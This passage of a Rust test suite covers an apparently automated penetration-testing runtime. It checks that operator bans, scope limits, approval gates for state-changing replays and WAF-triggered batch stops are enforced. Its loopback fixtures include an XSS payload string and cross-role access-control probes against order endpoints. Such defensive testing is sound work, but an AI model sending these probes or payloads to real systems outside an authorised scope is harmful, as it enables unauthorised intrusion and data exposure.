                ..ban_rule("ban-sms", "/sso/sendSms")
            },
        )
        .unwrap();
    assert_eq!(st.policy.deny_rules[0].path_pattern, "/sso/sendsms");

    // Worker, Verifier replay, and the operator's own repeater are all refused.
    for (actor, who) in [
        (ActorRole::Worker, "worker-1"),
        (ActorRole::Verifier, "verifier-1"),
        (ActorRole::Operator, "operator"),
    ] {
        let err = broker
            .http_request(actor, who, ban_get(banned.clone()))
            .await
            .unwrap_err();
        assert!(
            matches!(&err, crate::RuntimeError::Denied(m) if m.contains("operator ban `/sso/sendSms`")),
            "{who}: {err}"
        );
    }
    // So is the path typed straight into a command, and a browser render of it.
    let err = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "curl".into(),
                args: vec!["-s".into(), banned.clone()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::NetworkRead,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, crate::RuntimeError::Denied(ref m) if m.contains("operator ban")),
        "{err}"
    );
    let err = broker
        .browser_render(ActorRole::Worker, "worker-1", &banned, 500)
        .await
        .unwrap_err();
    assert!(
        matches!(err, crate::RuntimeError::Denied(ref m) if m.contains("operator ban")),
        "{err}"
    );

    tokio::time::sleep(Duration::from_millis(100)).await;
    assert_eq!(
        seen.lock().unwrap().len(),
        before,
        "no request to a banned path may reach the target"
    );
    // Every refusal is on the ledger as a Denied execution.
    let denied = store
        .read_arc()
        .unwrap()
        .executions
        .values()
        .filter(|e| {
            e.status == holmes_kernel::ExecutionStatus::Denied
                && e.error
                    .as_deref()
                    .is_some_and(|e| e.contains("operator ban"))
        })
        .count();
    // Every refusal (including `browser_render`, #52.3) is recorded as a `Denied` execution.
    assert_eq!(
        denied, 5,
        "3 http + 1 shell + 1 browser_render refusal on the ledger"
    );

    // A longer sibling path is NOT collateral damage.
    let ok = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            ban_get(format!("{base}/sso/sendSmsV2")),
        )
        .await
        .unwrap();
    assert_eq!(ok.status, 200);

    // Lifting the ban restores access immediately.
    let rev = store.read_arc().unwrap().revision;
    store.lift_deny_rule(rev, "ban-sms").unwrap();
    let ok = broker
        .http_request(ActorRole::Verifier, "verifier-1", ban_get(banned))
        .await
        .unwrap();
    assert_eq!(ok.status, 200);
}

#[tokio::test]
async fn egress_proxy_refuses_banned_paths_and_banned_hosts() {
    let temp = tempfile::tempdir().unwrap();
    let (port, seen) = spawn_ban_echo().await;
    let store = open_ban_case(
        &temp.path().join("case-proxy-bans"),
        "case-proxy-bans",
        port,
    );
    let st = store.read_arc().unwrap();
    let mut policy = st.policy.clone();
    policy.deny_rules = vec![
        ban_rule("ban-sms", "/sso/sendSms"),
        holmes_kernel::DenyRule {
            id: "ban-host".into(),
            label: "blocked.example.com".into(),
            host: Some("blocked.example.com".into()),
            path_pattern: "/*".into(),
            ..ban_rule("ban-host", "/*")
        },
    ];
    store
        .update_policy(st.revision, policy, "bans for proxy test")
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store, ApprovalHub::new(), tx).unwrap();
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .build()
        .unwrap();

    // Plain HTTP through the proxy: banned path => 403 and nothing reaches the target.
    let resp = client
        .get(format!("http://127.0.0.1:{port}/sso/sendSms"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status().as_u16(), 403);
    // Allowed path => forwarded.
    let resp = client
        .get(format!("http://127.0.0.1:{port}/api/orders"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status().as_u16(), 200);
    let seen = seen.lock().unwrap().clone();
    assert_eq!(
        seen.len(),
        1,
        "only the allowed request was forwarded: {seen:?}"
    );

    // CONNECT only exposes the host, but a host-wide ban is still enforced.
    let proxy_port = broker.proxy_info().await.unwrap().1;
    let mut stream = tokio::net::TcpStream::connect(("127.0.0.1", proxy_port))
        .await
        .unwrap();
    stream
        .write_all(
            b"CONNECT blocked.example.com:443 HTTP/1.1\r\nHost: blocked.example.com:443\r\n\r\n",
        )
        .await
        .unwrap();
    let mut buf = Vec::new();
    let mut tmp = [0u8; 256];
    let n = stream.read(&mut tmp).await.unwrap();
    buf.extend_from_slice(&tmp[..n]);
    let head = String::from_utf8_lossy(&buf).into_owned();
    assert!(
        head.starts_with("HTTP/1.1 403"),
        "CONNECT to a banned host must be refused: {head}"
    );
}

#[tokio::test]
async fn verifier_replays_state_changing_requests_only_with_approval() {
    let temp = tempfile::tempdir().unwrap();
    let (port, seen) = spawn_ban_echo().await;
    let store = open_ban_case(&temp.path().join("case-verifier"), "case-verifier", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_millis(300));
    let base = format!("http://127.0.0.1:{port}");
    let art = store
        .store_artifact(ActorRole::Worker, "worker-1", "text/plain", "e", b"e")
        .unwrap();
    let propose = |id: &str, method: &str, path: &str| {
        store
            .propose_finding(
                ActorRole::Worker,
                "worker-1",
                Finding {
                    id: id.into(),
                    title: format!("t-{id}"),
                    class: FindingClass::BrokenAccessControl,
                    severity_candidate: SeverityCandidate::High,
                    cwe: None,
                    target: format!("{base}{path}"),
                    summary: "s".into(),
                    impact: "i".into(),
                    remediation: None,
                    hypothesis_id: None,
                    primitive_ids: BTreeSet::new(),
                    artifact_hashes: [art.hash.clone()].into(),
                    verification: VerificationSpec::HttpReplay {
                        method: method.into(),
                        url: format!("{base}{path}"),
                        headers: BTreeMap::new(),
                        body: None,
                        expect_status: Some(200),
                        expect_body_contains: Some("ok".into()),
                        expect_header_contains: None,
                        negative_control_url: None,
                        negative_control_method: None,
                        negative_control_headers: BTreeMap::new(),
                        negative_control_body: None,
                        negative_control_must_not_contain: None,
                        negative_control_must_not_contain_header: None,
                        object_id_location: None,
                        sentinel_object_id: None,
                    },
                    status: FindingStatus::Candidate,
                    proposed_by: "worker-1".into(),
                    proposed_at_revision: 0,
                    verifications: Vec::new(),
                    signoff: None,
                    granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                    root_cause_key: None,
                    appends_to: None,
                    base_severity_candidate: None,
                    instances: Vec::new(),
                },
            )
            .unwrap();
    };

    // An idempotent read still verifies without bothering the operator (unchanged behaviour).
    propose("f-read", "GET", "/api/orders/summary");
    let receipt = broker
        .run_verification("verifier-1", None, "f-read")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Verified);

    // A `DELETE` written by the proposer is NOT a free pass anymore: it goes through the
    // Risk Gate (ExploitDelivery => Approve) and, with nobody approving, is Inconclusive.
    propose("f-delete", "DELETE", "/api/orders/1");
    let approvals_before = store.read_arc().unwrap().approvals.len();
    let receipt = broker
        .run_verification("verifier-1", None, "f-delete")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Inconclusive);
    assert!(
        receipt
            .summary
            .contains("verification replay was not executed"),
        "{}",
        receipt.summary
    );
    assert_eq!(
        store.read_arc().unwrap().approvals.len() - approvals_before,
        1,
        "the operator is asked, once"
    );
    assert_eq!(
        store.read_arc().unwrap().findings["f-delete"].status,
        FindingStatus::Candidate
    );
    assert!(
        !seen.lock().unwrap().iter().any(|l| l.starts_with("DELETE")),
        "the state-changing replay never reached the target"
    );

    // A replay the runtime refuses for policy reasons is recorded, not dropped.
    let rev = store.read_arc().unwrap().revision;
    store
        .add_deny_rule(rev, ban_rule("ban-order", "/api/orders/2"))
        .unwrap();
    propose("f-banned", "GET", "/api/orders/2");
    let receipt = broker
        .run_verification("verifier-2", None, "f-banned")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Inconclusive);
    assert!(
        receipt.summary.contains("operator ban"),
        "{}",
        receipt.summary
    );
    assert_eq!(
        store.read_arc().unwrap().findings["f-banned"]
            .verifications
            .len(),
        1,
        "the refusal is a receipt on the ledger"
    );
    assert!(
        !seen
            .lock()
            .unwrap()
            .iter()
            .any(|l| l.contains("/api/orders/2")),
        "no request to the banned path reached the target"
    );
}

// ---------------------------------------------------------------------------
// P4-ENDPOINT-LEDGER / P4-HTTP-BATCH: on-wire observations, batches, script receipts
// ---------------------------------------------------------------------------

use holmes_kernel::EndpointSignal;

#[derive(Default)]
struct LedgerTargetState {
    seen: std::sync::Mutex<Vec<String>>,
    in_flight: std::sync::atomic::AtomicUsize,
    max_in_flight: std::sync::atomic::AtomicUsize,
}

/// Loopback target: a WAF block page on `/waf`, a slow reply on `/slow`, JSON elsewhere.
/// Tracks how many requests were in flight at once so batch concurrency is observable.
async fn spawn_ledger_target() -> (u16, Arc<LedgerTargetState>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let state = Arc::new(LedgerTargetState::default());
    let srv = Arc::clone(&state);
    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let state = Arc::clone(&srv);
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                loop {
                    let n = match stream.read(&mut tmp).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => n,
                    };
                    buf.extend_from_slice(&tmp[..n]);
                    if buf.windows(4).any(|w| w == b"\r\n\r\n") || buf.len() > 16384 {
                        break;
                    }
                }
                let request_line = String::from_utf8_lossy(&buf)
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                state.seen.lock().unwrap().push(request_line.clone());
                let path = request_line.split_whitespace().nth(1).unwrap_or("/");
                let now = state
                    .in_flight
                    .fetch_add(1, std::sync::atomic::Ordering::SeqCst)
                    + 1;
                state
                    .max_in_flight
                    .fetch_max(now, std::sync::atomic::Ordering::SeqCst);
                let delay = if path.starts_with("/slow") { 400 } else { 30 };
                tokio::time::sleep(Duration::from_millis(delay)).await;
                state
                    .in_flight
                    .fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
                let (status, content_type, body) = if path.starts_with("/waf") {
                    (
                        "403 Forbidden",
                        "text/html",
                        "<html><title>403 Forbidden</title><p>Request blocked by Web Application Firewall</p></html>",
                    )
                } else if path.starts_with("/api/orders/") {
                    (
                        "200 OK",
                        "application/json",
                        r#"{"id":1002,"owner":"user_b","addr_phone":"10000000000"}"#,
                    )
                } else {
                    ("200 OK", "application/json", r#"{"ok":true}"#)
                };
                let response = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(response.as_bytes()).await;
            });
        }
    });
    (port, state)
}

fn open_ledger_case(dir: &std::path::Path, case_id: &str, port: u16) -> CaseStore {
    let store = CaseStore::new(dir);
    store
        .open_case(
            case_id,
            "endpoint ledger",
            vec![TargetSpec::HostPort {
                host: "127.0.0.1".into(),
                port: Some(port),
                protocol: None,
            }],
            BoundaryPolicy::authorized_assessment_default(),
        )
        .unwrap();
    let st = store.read_arc().unwrap();
    let mut policy = st.policy.clone();
    policy.deny_rules = vec![ban_rule("ban-sms", "/sso/sendSms")];
    store
        .update_policy(st.revision, policy, "ban for ledger test")
        .unwrap();
    store
}

fn role_request(
    method: &str,
    url: String,
    role: Option<&str>,
    body: Option<&str>,
) -> HttpProbeRequest {
    HttpProbeRequest {
        method: method.into(),
        url,
        auth_role: role.map(ToOwned::to_owned),
        body: body.map(ToOwned::to_owned),
        ..Default::default()
    }
}

#[tokio::test]
async fn http_requests_and_proxy_traffic_fold_on_wire_endpoint_observations() {
    let temp = tempfile::tempdir().unwrap();
    let (port, _target) = spawn_ledger_target().await;
    let store = open_ledger_case(&temp.path().join("case-obs"), "case-obs", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");
    let at = |path: &str| format!("{origin}{path}");

    // Two order ids under two identities, a Verifier replay, an unauthenticated call,
    // and a GraphQL operation.
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                intent_id: Some("int-1".into()),
                ..role_request("GET", at("/api/orders/1002"), Some("user_a"), None)
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                intent_id: Some("int-2".into()),
                ..role_request("GET", at("/api/orders/1003"), Some("user_b"), None)
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Verifier,
            "verifier-1",
            role_request("GET", at("/api/orders/1002"), None, None),
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            role_request("GET", at("/api/profile"), Some("unauth"), None),
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            role_request(
                "POST",
                at("/graphql"),
                Some("user_a"),
                Some(r#"{"query":"{ allOrders { id } }"}"#),
            ),
        )
        .await
        .unwrap();
    // A banned endpoint: refused before any packet, and the refusal is observed.
    let refused = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                intent_id: Some("int-3".into()),
                ..role_request("POST", at("/sso/sendSms"), None, Some("{}"))
            },
        )
        .await
        .unwrap_err();
    assert!(refused.to_string().contains("operator ban"));

    let state = store.read_arc().unwrap();
    let orders = &state.endpoints[&format!("{origin}/api/orders/{{id}}")];
    assert_eq!(orders.methods.len(), 1);
    let roles = &orders.methods["GET"].vectors[""].roles;
    assert_eq!(roles.len(), 3, "{roles:?}");
    let user_a = &roles["user_a"];
    assert_eq!(
        (user_a.status, user_a.signal, user_a.on_wire),
        (Some(200), EndpointSignal::Allowed, true)
    );
    let cited = user_a.artifact_hash.clone().unwrap();
    assert!(
        state
            .artifacts
            .get(&cited)
            .is_some_and(|m| m.media_type == "application/vnd.holmes.http+json")
    );
    assert_eq!(roles["user_b"].status, Some(200));
    assert_eq!(roles["verifier"].status, Some(200));
    let profile_roles =
        &state.endpoints[&format!("{origin}/api/profile")].methods["GET"].vectors[""].roles;
    assert_eq!(
        profile_roles.len(),
        1,
        "unauth normalises to none: {profile_roles:?}"
    );
    assert!(profile_roles.contains_key("none"));
    assert_eq!(
        orders.intent_ids,
        BTreeSet::from(["int-1".to_string(), "int-2".to_string()])
    );
    assert!(orders.single_role_vectors().is_empty());
    let graphql = &state.endpoints[&format!("{origin}/graphql")];
    assert!(graphql.methods["POST"].vectors.contains_key("op:allOrders"));
    // Refused is not probed: nothing ever left for the banned endpoint.
    let sms = &state.endpoints[&format!("{origin}/sso/sendSms")];
    assert_eq!(sms.denied_attempts, 1);
    assert_eq!(
        sms.methods["POST"].vectors[""].roles["none"].signal,
        EndpointSignal::Denied
    );
    assert!(
        !sms.probed() && !sms.unprobed(),
        "a banned endpoint is neither tested nor a to-do"
    );
    // One append per request: the observation rides on the execution record.
    let http_execs = state
        .executions
        .values()
        .filter(|e| e.tool == "http_request")
        .count();
    assert_eq!(http_execs, 6);
    assert!(
        state
            .executions
            .values()
            .all(|e| e.tool != "http_request" || e.endpoint.is_some())
    );
    // No `EndpointsObserved` event was needed for on-wire traffic.
    assert!(
        !store
            .query_events(&holmes_kernel::EventQuery::default())
            .unwrap()
            .events
            .iter()
            .any(|ev| ev.event_type == "endpoints_observed")
    );
    drop(state);

    // Script traffic through the EgressProxy is observed too, with the proxy as role.
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .build()
        .unwrap();
    let resp = client.get(at("/api/orders/1009")).send().await.unwrap();
    assert_eq!(resp.status().as_u16(), 200);
    let resp = client.get(at("/sso/sendSms")).send().await.unwrap();
    assert_eq!(resp.status().as_u16(), 403);
    let state = store.read_arc().unwrap();
    let roles =
        &state.endpoints[&format!("{origin}/api/orders/{{id}}")].methods["GET"].vectors[""].roles;
    assert_eq!(roles["proxy"].status, Some(200));
    assert!(roles["proxy"].on_wire);
    assert!(
        state.endpoints[&format!("{origin}/api/orders/{{id}}")]
            .provenance
            .contains("proxy")
    );
    let sms = &state.endpoints[&format!("{origin}/sso/sendSms")];
    assert_eq!(sms.denied_attempts, 2);
    assert_eq!(
        sms.methods["GET"].vectors[""].roles["proxy"].signal,
        EndpointSignal::Denied
    );
}

#[tokio::test]
async fn http_batch_is_gated_bounded_and_stops_on_waf() {
    use crate::MAX_HTTP_BATCH_ITEMS;
    let temp = tempfile::tempdir().unwrap();
    let (port, target) = spawn_ledger_target().await;
    let (other_port, other_target) = spawn_ledger_target().await;
    let store = open_ledger_case(&temp.path().join("case-batch"), "case-batch", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(256);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");

    // Fail fast, before the first packet: empty, oversized, out of scope, approval-gated.
    let batch = |items: Vec<HttpProbeRequest>, concurrency: usize, stop: bool| {
        broker.http_batch(
            ActorRole::Worker,
            "worker-1",
            items.into_iter().map(|r| (None, r)).collect(),
            concurrency,
            stop,
        )
    };
    assert!(batch(Vec::new(), 4, true).await.is_err());
    let too_many = (0..=MAX_HTTP_BATCH_ITEMS)
        .map(|i| role_request("GET", format!("{origin}/ok?i={i}"), None, None))
        .collect();
    assert!(
        batch(too_many, 4, true)
            .await
            .unwrap_err()
            .to_string()
            .contains("limited to 64")
    );
    let all_oos = vec![role_request(
        "GET",
        format!("http://127.0.0.1:{other_port}/ok"),
        None,
        None,
    )];
    let err = batch(all_oos, 4, true).await.unwrap_err().to_string();
    assert!(
        err.contains("http_batch request #0") && err.contains("BoundaryPolicy"),
        "{err}"
    );
    let all_gated = vec![role_request("DELETE", format!("{origin}/ok"), None, None)];
    let err = batch(all_gated, 4, true).await.unwrap_err().to_string();
    assert!(
        err.contains("interactive approval") && err.contains("request #0"),
        "{err}"
    );
    let banned = vec![role_request(
        "GET",
        format!("{origin}/sso/sendSms"),
        None,
        None,
    )];
    assert!(
        batch(banned, 4, true)
            .await
            .unwrap_err()
            .to_string()
            .contains("operator ban")
    );
    assert!(
        target.seen.lock().unwrap().is_empty(),
        "nothing was sent: {:?}",
        target.seen
    );
    assert!(other_target.seen.lock().unwrap().is_empty());

    // 20 distinct requests with 3 exact duplicates, and a WAF page in the middle.
    let mut items: Vec<HttpProbeRequest> = Vec::new();
    for i in 0..10 {
        items.push(role_request(
            "GET",
            format!("{origin}/ok?i={i}"),
            Some("user_a"),
            None,
        ));
    }
    items.push(role_request("GET", format!("{origin}/waf"), None, None));
    for i in 10..20 {
        items.push(role_request(
            "GET",
            format!("{origin}/ok?i={i}"),
            Some("user_b"),
            None,
        ));
    }
    for i in 0..3 {
        items.push(role_request(
            "GET",
            format!("{origin}/ok?i={i}"),
            Some("user_a"),
            None,
        ));
    }
    let batch_res = batch(items, 4, true).await.unwrap();
    assert!(batch_res.stopped_early.is_some(), "{batch_res:?}");
    // Distinct requests = 21; the batch stopped early, so fewer than that were sent...
    assert!(
        batch_res.sent < 21,
        "batch should stop early: {}",
        batch_res.sent
    );
    // ...but at least the WAF hit itself and everything that was already in flight.
    assert!(batch_res.sent >= 5, "{}", batch_res.sent);
    let max_seen = target
        .max_in_flight
        .load(std::sync::atomic::Ordering::SeqCst);
    assert!(
        (2..=4).contains(&max_seen),
        "concurrency must be bounded by 4 and actually used: {max_seen}"
    );
    let mut indexes: Vec<usize> = batch_res.outcomes.iter().map(|o| o.index).collect();
    indexes.sort_unstable();
    assert_eq!(
        indexes,
        (0..batch_res.sent).collect::<Vec<_>>(),
        "outcomes are in request order"
    );
    assert!(
        batch_res
            .outcomes
            .iter()
            .all(|o| o.artifact_hash.is_some() && o.execution_id.is_some())
    );
    assert!(
        batch_res
            .outcomes
            .iter()
            .any(|o| o.signal == EndpointSignal::WafBlock)
    );
    let seen = target.seen.lock().unwrap().clone();
    assert_eq!(
        seen.len(),
        batch_res.sent,
        "every sent request reached the target exactly once"
    );
    assert_eq!(seen.iter().filter(|l| l.contains("/waf")).count(), 1);

    let state = store.read_arc().unwrap();
    let ok = &state.endpoints[&format!("{origin}/ok")];
    assert_eq!(ok.methods["GET"].request_count as usize, batch_res.sent - 1);
    let roles = &ok.methods["GET"].vectors[""].roles;
    assert!(roles.contains_key("user_a") && roles.contains_key("user_b"));
    assert_eq!(
        state.endpoints[&format!("{origin}/waf")].methods["GET"].vectors[""].roles["none"].signal,
        EndpointSignal::WafBlock
    );
    // Exact duplicates were collapsed: no role saw more than 20 requests.
    let total_ok: u32 = roles.values().map(|o| o.request_count).sum();
    assert!(total_ok <= 20, "{total_ok}");

    // Without the early stop everything distinct is sent.
    let before = target.seen.lock().unwrap().len();
    let full = (0..6)
        .map(|i| role_request("GET", format!("{origin}/full?i={i}"), None, None))
        .collect();
    let batch_res = batch(full, 8, false).await.unwrap();
    assert_eq!(
        (batch_res.sent, batch_res.stopped_early.is_none()),
        (6, true)
    );
    assert_eq!(target.seen.lock().unwrap().len(), before + 6);
}

#[tokio::test]
async fn script_receipts_are_harvested_as_self_reported_evidence() {
    use crate::SCRIPT_RECEIPT_MEDIA_TYPE;
    let temp = tempfile::tempdir().unwrap();
    let (port, _target) = spawn_ledger_target().await;
    let (other_port, _other) = spawn_ledger_target().await;
    let store = open_ledger_case(&temp.path().join("case-receipts"), "case-receipts", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");

    // The helper is seeded into every workspace and importable from any script.
    let helper =
        std::fs::read_to_string(store.workspace_dir().join("tools/holmes_http.py")).unwrap();
    assert!(helper.contains("HOLMES_HTTP_RECEIPTS"));

    let script = r#"
import sys
import holmes_http
base, other = sys.argv[1], sys.argv[2]
holmes_http.request("GET", base + "/api/orders/1002", role="user_a")
holmes_http.request("GET", base + "/api/items?userId=7", role="user_b")
# Out of scope: must never enter the ledger.
holmes_http.request("GET", other + "/out/of/scope", role="user_a")
# A transport failure produces no receipt: nothing reached the target as far as we know.
try:
    holmes_http.request("GET", base + "/slow", role="user_a", timeout=0.01)
    print("UNEXPECTED: slow request completed")
except Exception as exc:
    print("transport error as expected:", type(exc).__name__)
print("done")
"#;
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "scratch/receipt_probe.py",
            script.as_bytes(),
        )
        .unwrap();
    let run = || ShellExecRequest {
        command: "python3".into(),
        args: vec![
            "scratch/receipt_probe.py".into(),
            origin.clone(),
            format!("http://127.0.0.1:{other_port}"),
        ],
        cwd: None,
        env: BTreeMap::new(),
        stdin: None,
        timeout_secs: 60,
        action_class: holmes_kernel::RiskActionClass::LocalAnalysis,
        target: None,
        intent_id: Some("int-receipts".into()),
        session_slot: None,
    };
    let first = broker
        .exec_shell(ActorRole::Worker, "worker-1", run())
        .await
        .unwrap();
    assert_eq!(
        first.exit_code,
        Some(0),
        "stdout={} stderr={}",
        first.stdout_preview,
        first.stderr_preview
    );
    assert!(
        first.stdout_preview.contains("transport error as expected"),
        "{}",
        first.stdout_preview
    );
    let receipt_file = store
        .workspace_dir()
        .join("intents/int-receipts/.holmes_http_receipts.jsonl");
    assert_eq!(first.receipts_harvested, 2);

    let state = store.read_arc().unwrap();
    let orders = &state.endpoints[&format!("{origin}/api/orders/{{id}}")];
    let user_a = &orders.methods["GET"].vectors[""].roles["user_a"];
    assert_eq!(
        (user_a.status, user_a.on_wire, user_a.request_count),
        (Some(200), false, 1)
    );
    assert!(orders.self_reported_only());
    assert_eq!(orders.provenance, BTreeSet::from(["script".to_string()]));
    assert_eq!(
        orders.intent_ids,
        BTreeSet::from(["int-receipts".to_string()])
    );
    let items = &state.endpoints[&format!("{origin}/api/items")];
    assert!(items.methods["GET"].vectors.contains_key("param:userId"));
    assert!(
        items.methods["GET"].vectors["param:userId"]
            .roles
            .contains_key("user_b")
    );
    assert!(!state.endpoints.keys().any(|k| k.contains("/out/of/scope")));
    assert!(!state.endpoints.keys().any(|k| k.contains("/slow")));
    // The raw receipts are evidence under their own media type, and the ledger cites them.
    let receipt = state
        .artifacts
        .values()
        .find(|m| m.media_type == SCRIPT_RECEIPT_MEDIA_TYPE)
        .expect("script receipt artifact");
    let lines = String::from_utf8(store.read_artifact(&receipt.hash).unwrap()).unwrap();
    assert_eq!(lines.lines().count(), 2);
    assert!(lines.contains("\"role\":\"user_b\"") && lines.contains("/api/items?userId=7"));
    assert_eq!(user_a.artifact_hash.as_deref(), Some(receipt.hash.as_str()));
    let events = store
        .query_events(&holmes_kernel::EventQuery::default())
        .unwrap();
    assert_eq!(
        events
            .events
            .iter()
            .filter(|ev| ev.event_type == "endpoints_observed")
            .count(),
        1
    );
    drop(state);
    // The script wrote three lines (the out-of-scope one included); only two entered the ledger.
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        3
    );

    // A second run appends two more lines; only those are harvested (offset based).
    let second = broker
        .exec_shell(ActorRole::Worker, "worker-1", run())
        .await
        .unwrap();
    assert_eq!(second.receipts_harvested, 2);
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        6
    );
    let state = store.read_arc().unwrap();
    let user_a =
        &state.endpoints[&format!("{origin}/api/orders/{{id}}")].methods["GET"].vectors[""].roles["user_a"];
    assert_eq!(user_a.request_count, 2);
    assert!(
        state
            .artifacts
            .values()
            .filter(|m| m.media_type == SCRIPT_RECEIPT_MEDIA_TYPE)
            .count()
            == 2
    );

    // Once the runtime sees the same endpoint on the wire, it stops being self-reported only.
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            role_request(
                "GET",
                format!("{origin}/api/orders/1002"),
                Some("user_a"),
                None,
            ),
        )
        .await
        .unwrap();
    let state = store.read_arc().unwrap();
    let orders = &state.endpoints[&format!("{origin}/api/orders/{{id}}")];
    assert!(!orders.self_reported_only());
    assert!(orders.provenance.contains("runtime") && orders.provenance.contains("script"));

    // Without an intent there is no receipt file to write to, and nothing is harvested.
    broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                intent_id: None,
                ..run()
            },
        )
        .await
        .unwrap();
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        6
    );
}

#[tokio::test]
async fn prefix_artifact_reads_subdir_receipts_proxy_ban_hygiene_and_verifier_contracts() {
    let temp = tempfile::tempdir().unwrap();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 2048];
                loop {
                    let n = match s.read(&mut tmp).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => n,
                    };
                    buf.extend_from_slice(&tmp[..n]);
                    if buf.windows(4).any(|w| w == b"\r\n\r\n") || buf.len() > 8192 {
                        break;
                    }
                }
                let req_line = String::from_utf8_lossy(&buf)
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let (ct, body) = if req_line.contains("/xss-json") {
                    (
                        "application/json",
                        r#"{"echo":"\u003cscript\u003ealert(1)"}"#,
                    )
                } else if req_line.contains("/xss-html") {
                    (
                        "text/html; charset=utf-8",
                        "<html><body><script>alert(1)</script></body></html>",
                    )
                } else {
                    ("application/json", r#"{"ok":true}"#)
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let store = open_ban_case(&temp.path().join("case-fixes"), "case-fixes", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");

    // 1. 12-char artifact prefix resolves cleanly through `fs_read("artifact:<prefix>")`.
    let art = store
        .store_artifact(
            ActorRole::Worker,
            "worker-1",
            "text/plain",
            "captured",
            b"secret-payload-99",
        )
        .unwrap();
    let prefix = &art.hash[..12];
    let read_back = broker
        .fs_read(&format!("artifact:{prefix}"), None, None)
        .unwrap();
    assert_eq!(read_back, "secret-payload-99");

    // 2. `holmes_http.py` harvests receipts even when `cwd` is a nested subdirectory.
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-sub/probe.py",
            format!(
                "import holmes_http\nr = holmes_http.holmes_get('{origin}/api/ping', role='user_a')\nassert r.status_code == 200\n"
            )
            .as_bytes(),
        )
        .unwrap();
    let sub_res = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "python3".into(),
                args: vec!["probe.py".into()],
                cwd: Some("intents/int-sub".into()),
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::NetworkRead,
                target: Some(origin.clone()),
                intent_id: Some("int-sub".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(
        sub_res.exit_code,
        Some(0),
        "stderr={}",
        sub_res.stderr_preview
    );
    assert_eq!(sub_res.receipts_harvested, 1);

    // 3. Proxy-refused banned requests do NOT emit a fake 403 AuthWall script receipt.
    let rev = store.read_arc().unwrap().revision;
    store
        .add_deny_rule(rev, ban_rule("ban-sms", "/sso/sendSms"))
